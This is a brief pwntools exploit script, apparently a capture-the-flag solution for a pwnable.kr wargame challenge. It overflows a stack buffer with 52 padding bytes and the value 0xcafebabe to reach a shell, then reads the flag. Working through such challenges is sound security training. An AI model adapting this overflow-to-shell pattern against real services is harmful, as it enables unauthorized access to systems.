from pwn import *
p = remote('pwnable.kr', 10003)
p.sendline(b'A'*52 + p32(0xcafebabe))
p.sendline(b'cat flag')
p.interactive()
